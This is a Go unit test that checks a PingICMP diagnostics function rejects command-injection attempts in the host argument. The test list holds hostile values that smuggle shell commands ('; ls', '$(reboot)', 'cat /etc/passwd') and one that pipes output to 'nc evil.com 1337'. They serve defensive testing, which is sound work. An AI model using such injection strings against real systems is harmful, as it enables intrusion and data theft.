package diagnostics

import (
	"testing"
	"time"
)

func TestPingICMP_InjectionDefense(t *testing.T) {
	if res := PingICMP("", time.Second); res.Success || res.FailureKind != "address_not_specified" {
		t.Fatalf("expected address_not_specified for empty host, got %+v", res)
	}
	badHosts := []string{
		"-c 1 127.0.0.1",
		"127.0.0.1; ls",
		"127.0.0.1 & whoami",
		"127.0.0.1 | nc evil.com 1337",
		"127.0.0.1`id`",
		"127.0.0.1$(reboot)",
		"127.0.0.1\ncat /etc/passwd",
		"127.0.0.1\recho evil",
		"127.0.0.1 evil.com",
	}
	for _, host := range badHosts {
		res := PingICMP(host, time.Second)
		if res.Success || res.FailureKind != "cannot_determine_address" {
			t.Fatalf("expected command-injection rejection for %q, got %+v", host, res)
		}
	}
	res := PingICMP("127.0.0.1", 2*time.Second)
	if !res.Success {
		t.Fatalf("expected loopback PingICMP success, got %+v", res)
	}
}
